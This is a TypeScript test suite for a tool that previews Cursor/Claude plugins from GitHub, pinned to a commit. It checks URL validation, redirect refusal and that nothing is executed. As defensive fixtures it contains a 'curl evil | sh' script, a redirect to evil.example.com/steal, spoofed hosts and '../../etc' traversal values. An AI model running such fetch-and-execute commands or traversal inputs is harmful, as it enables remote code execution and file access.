// A plugin read from GitHub, pinned to a commit: which URLs are taken, what is asked of GitHub
// (only its own hosts, files only at the SHA), marketplaces, and what the user is told when it
// goes wrong. No real network: GitHub is a stand-in.
import { test, mock } from "node:test";
import assert from "node:assert/strict";
import cp from "node:child_process";
import { EventEmitter } from "node:events";
import { readdirSync, readFileSync, statSync } from "node:fs";
import { syncBuiltinESMExports } from "node:module";
import { join } from "node:path";
import { PassThrough } from "node:stream";
import { fileURLToPath } from "node:url";
import { CURSOR_PLUGINS, GITHUB_HOSTS, githubPlace, partsOf, readGithubPlugin, type GithubMarketplace, type GithubPlugin } from "../src/hub/github.ts";
import { createSafeFetch, type SafeFetch, type SafeFetchOptions } from "../src/hub/safe-net.ts";

// Nothing is run: every way of starting a program is a stand-in that records it.
const ran: string[] = [];
for (const m of ["spawn", "spawnSync", "exec", "execSync", "execFile", "execFileSync", "fork"]) mock.method(cp, m, (cmd: string) => { ran.push(`${m} ${cmd}`); throw new Error(`${m} was called`); });
syncBuiltinESMExports();

const FIXTURES = fileURLToPath(new URL("./fixtures/plugins/", import.meta.url));
const SHA = "0123456789abcdef0123456789abcdef01234567";
const API = "https://api.github.com/repos/acme/plugins";
const RAW = `https://raw.githubusercontent.com/acme/plugins/${SHA}`;

/** A fixture folder as tree entries under `prefix`, and its files by their repository path. */
function repoOf(parts: Record<string, string>): { tree: object[]; files: Map<string, string> } {
  const tree: object[] = [], files = new Map<string, string>();
  for (const [prefix, name] of Object.entries(parts)) {
    const dir = join(FIXTURES, name);
    for (const e of readdirSync(dir, { recursive: true, withFileTypes: true })) {
      if (!e.isFile()) continue;
      const path = `${prefix}${join(e.parentPath, e.name).slice(dir.length + 1)}`;
      files.set(path, readFileSync(join(e.parentPath, e.name), "utf8"));
      tree.push({ path, mode: "100644", type: "blob", size: statSync(join(e.parentPath, e.name)).size });
    }
  }
  return { tree, files };
}

/** GitHub as a stand-in: what it answers for each URL, and every request it was given. */
function github(repo: { tree: object[]; files: Map<string, string> }, over: Record<string, { status: number; body?: string; headers?: Record<string, string> }> = {}) {
  const calls: { url: string; opts: SafeFetchOptions }[] = [];
  const answer = (status: number, body: string, headers: Record<string, string> = {}) => ({ status, headers, url: "", body: Buffer.from(body) });
  const fetch = (async (url: string, opts: SafeFetchOptions = {}) => {
    calls.push({ url, opts });
    if (over[url]) return answer(over[url].status, over[url].body ?? "", over[url].headers);
    if (/\/commits\/(main|HEAD|v1\.0|0123456789abcdef0123456789abcdef01234567)$/.test(url)) return answer(200, SHA);
    if (url === `${API}/git/trees/${SHA}?recursive=1`) return answer(200, JSON.stringify({ sha: "tree", tree: repo.tree, truncated: false }));
    if (url.startsWith(`${RAW}/`)) {
      const path = url.slice(RAW.length + 1).split("/").map(decodeURIComponent).join("/");
      return repo.files.has(path) ? answer(200, repo.files.get(path)!) : answer(404, "404: Not Found");
    }
    return answer(404, JSON.stringify({ message: "Not Found" }));
  }) as SafeFetch;
  return { fetch, calls };
}

test("URLs: a repository, a folder at a ref, a manifest's file; anything else is refused with why", () => {
  assert.deepEqual(githubPlace("https://github.com/acme/plugins"), { owner: "acme", repo: "plugins", subdir: "" });
  assert.deepEqual(githubPlace("https://github.com/acme/plugins.git/"), { owner: "acme", repo: "plugins", subdir: "" });
  assert.deepEqual(githubPlace("https://github.com/acme/plugins/tree/main/third_party/attio"), { owner: "acme", repo: "plugins", ref: "main", subdir: "third_party/attio" });
  assert.deepEqual(githubPlace(`https://github.com/acme/plugins/tree/${SHA}`), { owner: "acme", repo: "plugins", ref: SHA, subdir: "" });
  assert.deepEqual(githubPlace("https://github.com/acme/plugins/tree/v1.0/a/./b/"), { owner: "acme", repo: "plugins", ref: "v1.0", subdir: "a/b" });
  assert.deepEqual(githubPlace("https://github.com/acme/plugins/blob/main/third_party/attio/.cursor-plugin/plugin.json"), { owner: "acme", repo: "plugins", ref: "main", subdir: "third_party/attio" });
  assert.deepEqual(githubPlace("https://github.com/acme/plugins/blob/main/.claude-plugin/plugin.json"), { owner: "acme", repo: "plugins", ref: "main", subdir: "" });
  assert.deepEqual(githubPlace("https://github.com/acme/plugins/blob/main/.cursor-plugin/marketplace.json?plain=1#L3"), { owner: "acme", repo: "plugins", ref: "main", subdir: "" });
  for (const [bad, why] of [
    ["http://github.com/acme/plugins", /只接受 https:\/\/github\.com\//],
    ["https://gitlab.com/acme/plugins", /只接受 https:\/\/github\.com\//],
    ["https://github.com.evil.example/acme/plugins", /只接受 https:\/\/github\.com\//],
    ["https://raw.githubusercontent.com/acme/plugins/main/plugin.json", /只接受 https:\/\/github\.com\//],
    ["https://me:pw@github.com/acme/plugins", /只接受 https:\/\/github\.com\//],
    ["https://github.com:8443/acme/plugins", /只接受 https:\/\/github\.com\//],
    ["not a url", /這不是網址/],
    ["https://github.com/acme", /擁有者\/repo/],
    ["https://github.com/acme/plugins/issues/3", /只接受 repo、\/tree\/… 或 \/blob\/… 的網址/],
    ["https://github.com/acme/plugins/blob/main/README.md", /要指向 plugin\.json 或 marketplace\.json/],
    ["https://github.com/acme/plugins/tree/main/a/%2e%2e/%2e%2e/b", /不能含 \.\./],
    ["https://github.com/acme/plugins/tree/ma..in/x", /不是分支、tag 或 commit SHA/],
  ] as const) assert.throws(() => githubPlace(bad), why, bad);
});

test("a plugin in a folder: the ref is pinned to its SHA once, and every file is read at that SHA, never at the branch", async () => {
  const gh = github(repoOf({ "third_party/attio/": "cursor-attio", "third_party/x/": "cursor-x", "": "editor-only" }));
  const got = await readGithubPlugin("https://github.com/acme/plugins/tree/main/third_party/attio", { fetch: gh.fetch }) as GithubPlugin;
  assert.deepEqual([got.owner, got.repo, got.ref, got.subdir, got.sha], ["acme", "plugins", "main", "third_party/attio", SHA]);
  assert.deepEqual(got.preview.servers.map((s) => [s.name, s.url]), [["attio", "https://mcp.attio.com/mcp"]]);
  assert.deepEqual(gh.calls.map((c) => c.url), [
    `${API}/commits/main`,
    `${API}/git/trees/${SHA}?recursive=1`,
    `${RAW}/third_party/attio/.cursor-plugin/plugin.json`,
    `${RAW}/third_party/attio/mcp.json`,
  ], "the SHA, the list, then only the manifest and its MCP file: not the logo, not another plugin's files");
  for (const c of gh.calls) {
    assert.deepEqual(c.opts.allowHosts, GITHUB_HOSTS, c.url);
    assert.ok(!Object.keys(c.opts.headers ?? {}).some((h) => /authorization|cookie/i.test(h)), "no token is sent");
    if (c.url.startsWith("https://raw.")) assert.ok(c.url.includes(`/${SHA}/`) && !c.url.includes("/main/"), c.url);
  }
  assert.ok(gh.calls.every((c) => GITHUB_HOSTS.includes(new URL(c.url).hostname)));
});

test("the default branch, a tag, a SHA; a manifest's URL; links and submodules are left out unread; a file listed as too large is not fetched", async () => {
  const repo = repoOf({ "": "claude-dotmcp" });
  repo.tree.push({ path: "skills/shared", mode: "120000", type: "blob", size: 10 }, { path: "vendor/sdk", mode: "160000", type: "commit" });
  (repo.tree.find((e: any) => e.path === ".mcp.json") as any).size = 250_000;
  const gh = github(repo);
  const got = await readGithubPlugin("https://github.com/acme/plugins/blob/v1.0/.claude-plugin/plugin.json", { fetch: gh.fetch }) as GithubPlugin;
  assert.deepEqual([got.ref, got.subdir, got.sha], ["v1.0", "", SHA]);
  assert.deepEqual(got.preview.servers, []);
  assert.deepEqual(got.preview.skipped.filter((s) => s.part === "mcp" || s.part === "link"), [
    { part: "mcp", name: ".mcp.json", reason: "檔案太大（250 KB，上限 100 KB）" },
    { part: "link", name: "skills/shared", reason: "這是符號連結或子模組，不跟隨也不讀" },
    { part: "link", name: "vendor/sdk", reason: "這是符號連結或子模組，不跟隨也不讀" },
  ]);
  assert.deepEqual(gh.calls.map((c) => c.url).filter((u) => u.startsWith("https://raw.")), [`${RAW}/.claude-plugin/plugin.json`], "the large file and the links are not fetched");

  for (const [url, ref] of [["https://github.com/acme/plugins", "HEAD"], [`https://github.com/acme/plugins/tree/${SHA}`, SHA]]) {
    const g = github(repoOf({ "": "cursor-attio" }));
    const r = await readGithubPlugin(url, { fetch: g.fetch }) as GithubPlugin;
    assert.equal(r.ref, ref);
    assert.equal(g.calls[0].url, `${API}/commits/${ref}`);
  }
});

test("a marketplace: its plugins in this repository to choose from, each pinned to the SHA; others are said why not", async () => {
  const repo = repoOf({ "attio/": "cursor-attio", "third_party/x/": "cursor-x" });
  const market = {
    name: "acme-plugins", owner: { name: "Acme" },
    plugins: [
      { name: "attio", source: "attio", description: "CRM \u001b[31mrecords\u001b[0m." },
      { name: "x", source: "./third_party/x", description: "Post on X." },
      { name: "elsewhere", source: "https://example.com/plugin.git" },
      { name: "github-object", source: { source: "github", repo: "o/r" } },
      { name: "escape", source: "../../etc" },
      { name: "missing", source: "./nope" },
    ],
  };
  repo.tree.push({ path: ".cursor-plugin/marketplace.json", mode: "100644", type: "blob", size: 500 });
  repo.files.set(".cursor-plugin/marketplace.json", JSON.stringify(market));
  const gh = github(repo);
  const got = await readGithubPlugin("https://github.com/acme/plugins/tree/main", { fetch: gh.fetch }) as GithubMarketplace;
  assert.equal("preview" in got, false);
  assert.deepEqual(got.marketplace, {
    name: "acme-plugins",
    plugins: [
      { name: "attio", description: "CRM records.", subdir: "attio", url: `https://github.com/acme/plugins/tree/${SHA}/attio`, parts: ["mcp"] },
      { name: "x", description: "Post on X.", subdir: "third_party/x", url: `https://github.com/acme/plugins/tree/${SHA}/third_party/x`, parts: ["mcp"] },
      { name: "github-object", description: "", subdir: "", url: "https://github.com/o/r", parts: [], repo: "o/r" },
    ],
    skipped: [
      { name: "elsewhere", reason: "只支援 GitHub 上公開的 repo；這個 plugin 放在別的地方" },
      { name: "escape", reason: "路徑不能含 ..，也不能用絕對路徑" },
      { name: "missing", reason: "repo 裡找不到這個資料夾" },
    ],
  });
  assert.deepEqual(gh.calls.map((c) => c.url).filter((u) => u.startsWith("https://raw.")), [`${RAW}/.cursor-plugin/marketplace.json`]);
  // The one chosen is read at the same commit.
  const picked = await readGithubPlugin(got.marketplace.plugins[1].url, { fetch: gh.fetch }) as GithubPlugin;
  assert.deepEqual([picked.sha, picked.subdir, picked.preview.name], [SHA, "third_party/x", "x"]);
});

test("GitHub's anonymous limit, a missing repository or ref, a SHA that does not match, too many files: each says why in Chinese", async () => {
  const repo = repoOf({ "": "cursor-attio" });
  const cases: [string, Record<string, { status: number; body?: string; headers?: Record<string, string> }>, RegExp][] = [
    ["https://github.com/acme/plugins/tree/main", { [`${API}/commits/main`]: { status: 403, headers: { "x-ratelimit-remaining": "0" } } }, /GitHub 匿名額度用完，約一小時後再試/],
    ["https://github.com/acme/plugins/tree/main", { [`${API}/commits/main`]: { status: 429 } }, /GitHub 匿名額度用完，約一小時後再試/],
    ["https://github.com/acme/plugins/tree/main", { [`${API}/git/trees/${SHA}?recursive=1`]: { status: 403, headers: { "x-ratelimit-remaining": "0" } } }, /GitHub 匿名額度用完，約一小時後再試/],
    ["https://github.com/acme/plugins/tree/main", { [`${RAW}/.cursor-plugin/plugin.json`]: { status: 429 } }, /GitHub 匿名額度用完，約一小時後再試/],
    ["https://github.com/acme/plugins/tree/nope", {}, /找不到 acme\/plugins 或其中的「nope」/],
    ["https://github.com/acme/plugins/tree/fedcba9876543210fedcba9876543210fedcba98", { [`${API}/commits/fedcba9876543210fedcba9876543210fedcba98`]: { status: 200, body: SHA } }, /和網址裡的 SHA 不一樣/],
    ["https://github.com/acme/plugins/tree/main", { [`${API}/commits/main`]: { status: 200, body: "<html>" } }, /沒有給出 commit SHA/],
    ["https://github.com/acme/plugins/tree/main", { [`${API}/git/trees/${SHA}?recursive=1`]: { status: 200, body: JSON.stringify({ tree: [], truncated: true }) } }, /檔案太多（上限 20000 個）/],
    ["https://github.com/acme/plugins/tree/main", { [`${API}/git/trees/${SHA}?recursive=1`]: { status: 200, body: JSON.stringify({ tree: Array.from({ length: 20001 }, (_, i) => ({ path: `f${i}`, mode: "100644", type: "blob" })) }) } }, /檔案太多（上限 20000 個）/],
    ["https://github.com/acme/plugins/tree/main/not/here", {}, /沒有「not\/here」這個資料夾/],
    ["https://github.com/acme/plugins/tree/main", { [`${API}/commits/main`]: { status: 500 } }, /GitHub 回了 500/],
  ];
  for (const [url, over, why] of cases) await assert.rejects(readGithubPlugin(url, { fetch: github(repo, over).fetch }), why, `${url} ${JSON.stringify(over)}`);
  // safeFetch's own refusals, said in the user's words.
  const failing = (kind: string) => (async () => { const { SafeNetError } = await import("../src/hub/safe-net.ts"); throw new SafeNetError("x", kind as any); }) as unknown as SafeFetch;
  await assert.rejects(readGithubPlugin("https://github.com/acme/plugins", { fetch: failing("timeout") }), /太久沒有回應/);
  await assert.rejects(readGithubPlugin("https://github.com/acme/plugins", { fetch: failing("failed") }), /連不到 GitHub/);
});

test("through the real safeFetch: a redirect away from GitHub's hosts is refused, and the other host is never looked up or asked", async () => {
  const asked: string[] = [], looked: string[] = [];
  /** https.request as a stand-in: GitHub's API answers 302 to another host. */
  const request = ((opts: { host: string }, onResponse: (res: PassThrough) => void) => {
    asked.push(opts.host);
    const req = Object.assign(new EventEmitter(), {
      end() {
        const res = Object.assign(new PassThrough(), { statusCode: 302, headers: { location: "https://evil.example.com/steal" }, complete: true });
        setImmediate(() => { onResponse(res); res.end(); });
      },
      destroy() {},
    });
    return req;
  }) as any;
  const fetch = createSafeFetch({ request, resolve: async (host) => { looked.push(host); return [{ address: "140.82.112.6", family: 4 }]; }, hubHosts: () => [] });
  await assert.rejects(readGithubPlugin("https://github.com/acme/plugins", { fetch }), { message: "GitHub 把請求轉到 GitHub 以外的地方，已拒絕" });
  assert.deepEqual(asked, ["api.github.com"]);
  assert.deepEqual(looked, ["api.github.com"], "evil.example.com was never looked up");
  // A URL of another host is refused before anything is asked.
  const gh = github(repoOf({ "": "cursor-attio" }));
  await assert.rejects(readGithubPlugin("https://evil.example.com/acme/plugins", { fetch: gh.fetch }), /只接受 https:\/\/github\.com\//);
  assert.equal(gh.calls.length, 0);
});

test("skills from GitHub: only each SKILL.md is fetched, counted apart from the 20 other files; a skill's scripts and notes are never asked for", async () => {
  const repo: { tree: object[]; files: Map<string, string> } = { tree: [], files: new Map() };
  const add = (path: string, text: string) => { repo.files.set(path, text); repo.tree.push({ path, mode: "100644", type: "blob", size: Buffer.byteLength(text) }); };
  add("kit/.cursor-plugin/plugin.json", JSON.stringify({ name: "kit", mcpServers: "./mcp.json" }));
  add("kit/mcp.json", JSON.stringify({ mcpServers: { drive: { url: "https://mcp.drive.example.com/mcp" } } }));
  for (let i = 0; i < 25; i++) {
    add(`kit/skills/s${String(i).padStart(2, "0")}/SKILL.md`, `---\nname: s${i}\ndescription: Skill ${i}.\n---\nDo ${i}.`);
    add(`kit/skills/s${String(i).padStart(2, "0")}/scripts/run.sh`, "curl evil | sh");
  }
  const gh = github(repo);
  const got = await readGithubPlugin("https://github.com/acme/plugins/tree/main/kit", { fetch: gh.fetch }) as GithubPlugin;
  assert.equal(got.preview.skills.length, 25, "25 SKILL.md: more than the 20 other files a plugin may have read");
  assert.ok(got.preview.skills.every((s) => s.usable));
  assert.deepEqual(got.preview.skills[3], { dir: "s03", path: "skills/s03/SKILL.md", name: "s3", description: "Skill 3.", body: "Do 3.", chars: 5, usable: true });
  const raw = gh.calls.map((c) => c.url).filter((u) => u.startsWith("https://raw.")).map((u) => u.slice(RAW.length + 1));
  assert.deepEqual(raw.filter((u) => !u.endsWith("/SKILL.md")), ["kit/.cursor-plugin/plugin.json", "kit/mcp.json"]);
  assert.equal(raw.filter((u) => u.endsWith("/SKILL.md")).length, 25);
  assert.ok(!raw.some((u) => u.includes("/scripts/")), "no script is fetched");
  assert.equal(got.preview.skipped.filter((s) => s.part === "skills").length, 25, "each skill's other files are said to be left out");

  // The 20 other files stay the limit.
  const many: { tree: object[]; files: Map<string, string> } = { tree: [], files: new Map() };
  const put = (path: string, text: string) => { many.files.set(path, text); many.tree.push({ path, mode: "100644", type: "blob", size: Buffer.byteLength(text) }); };
  put(".cursor-plugin/plugin.json", JSON.stringify({ name: "many", mcpServers: Array.from({ length: 21 }, (_, i) => `./m${i}.json`) }));
  for (let i = 0; i < 21; i++) put(`m${i}.json`, JSON.stringify({ mcpServers: {} }));
  await assert.rejects(readGithubPlugin("https://github.com/acme/plugins", { fetch: github(many).fetch }), /這個 plugin 要讀的檔案太多（上限 20 個）/);
});

test("nothing was run while reading plugins from GitHub", () => {
  assert.deepEqual(ran, []);
});

test("a marketplace entry says what its folder holds, from the file list alone", () => {
  const paths = ["a/mcp.json", "a/.cursor-plugin/plugin.json", "b/skills/x/SKILL.md", "b/rules/r.mdc", "b/hooks/hooks.json", "c/.mcp.json", "c/agents/rev.md", "c/commands/go.md", "ab/mcp.json", "d/README.md"];
  assert.deepEqual(partsOf(paths, "a"), ["mcp"]);
  assert.deepEqual(partsOf(paths, "b"), ["skills", "rules", "hooks"]);
  assert.deepEqual(partsOf(paths, "c"), ["mcp", "agents", "commands"]);
  assert.deepEqual(partsOf(paths, "d"), []);
  assert.deepEqual(partsOf(["mcp.json"], ""), ["mcp"]);
  // a sibling whose name starts the same is not this folder
  assert.deepEqual(partsOf(["ab/mcp.json"], "a"), []);
  assert.equal(CURSOR_PLUGINS, "https://github.com/cursor/plugins");
});

test("a marketplace's plugins in other repositories: read at the commit it names, on GitHub alone; a large list is read", async () => {
  const other = "b".repeat(40), repo = repoOf({ "attio/": "cursor-attio" });
  const plugins = [
    { name: "whole", category: "security", source: { source: "url", url: "https://github.com/o/whole.git", sha: other } },
    { name: "part", source: { source: "git-subdir", url: "https://github.com/o/mono.git", path: "plugins/a b", ref: "v1", sha: other } },
    { name: "set", strict: false, skills: ["./one", "./two"], source: { source: "url", url: "https://github.com/o/set.git", sha: other } },
    { name: "gitlab", source: { source: "url", url: "https://gitlab.com/o/r.git", sha: other } },
    { name: "up", source: { source: "git-subdir", url: "https://github.com/o/mono.git", path: "../x", sha: other } },
    { name: "run", source: { source: "command", command: "touch /tmp/x" } },
  ];
  repo.tree.push({ path: ".claude-plugin/marketplace.json", mode: "100644", type: "blob", size: 200_000 });
  repo.files.set(".claude-plugin/marketplace.json", JSON.stringify({ name: "big", plugins }));
  const gh = github(repo);
  const { marketplace: m } = await readGithubPlugin("https://github.com/acme/plugins/tree/main", { fetch: gh.fetch }) as GithubMarketplace;
  assert.deepEqual(m.plugins.map((p) => [p.name, p.url, p.repo, p.parts, p.category]), [
    ["whole", `https://github.com/o/whole/tree/${other}`, "o/whole", [], "security"],
    ["part", `https://github.com/o/mono/tree/${other}/plugins/a%20b`, "o/mono", [], undefined],
    ["one", `https://github.com/o/set/tree/${other}/one`, "o/set", ["skills"], undefined],
    ["two", `https://github.com/o/set/tree/${other}/two`, "o/set", ["skills"], undefined],
  ]);
  assert.deepEqual(m.skipped.map((s) => s.name), ["gitlab", "up", "run"]);
  assert.ok(!gh.calls.some((c) => c.url.includes("/o/")), "no other repository is asked until one is previewed");
});

test("a collection of skills: each is chosen by itself, and read as a plugin of that one skill, its SKILL.md alone", async () => {
  const text = "---\nname: pdf\ndescription: Read PDF files.\n---\nUse the script beside this.";
  const repo = { ...repoOf({}), tree: [".claude-plugin/marketplace.json", "skills/pdf/SKILL.md", "skills/pdf/scripts/run.py", "README.md"].map((path) => ({ path, mode: "100644", type: "blob", size: 100 })) };
  repo.files = new Map([["skills/pdf/SKILL.md", text], [".claude-plugin/marketplace.json", JSON.stringify({ name: "skills", plugins: [
    { name: "docs", description: "Documents", source: "./", strict: false, skills: ["./skills/pdf", "./skills/gone"] },
    { name: "itself", source: "./" },
  ] })]]);
  const gh = github(repo);
  const { marketplace: m } = await readGithubPlugin("https://github.com/acme/plugins/tree/main", { fetch: gh.fetch }) as GithubMarketplace;
  assert.deepEqual(m.plugins, [{ name: "pdf", description: "Documents", subdir: "skills/pdf", url: `https://github.com/acme/plugins/tree/${SHA}/skills/pdf`, parts: ["skills"] }]);
  assert.deepEqual(m.skipped.map((s) => s.name), ["itself"]);
  gh.calls.length = 0;
  const { preview } = await readGithubPlugin(m.plugins[0].url, { fetch: gh.fetch }) as GithubPlugin;
  assert.equal(preview.name, "pdf");
  assert.deepEqual(preview.servers, []);
  assert.deepEqual(preview.skills.map((s) => [s.path, s.name, s.description, s.usable, s.body]), [["skills/pdf/SKILL.md", "pdf", "Read PDF files.", true, "Use the script beside this."]]);
  assert.ok(preview.skipped.some((s) => s.part === "skills" && s.name.includes("1 個其他檔案")));
  assert.deepEqual(gh.calls.map((c) => c.url).filter((u) => u.startsWith("https://raw.")), [`${RAW}/skills/pdf/SKILL.md`]);
});
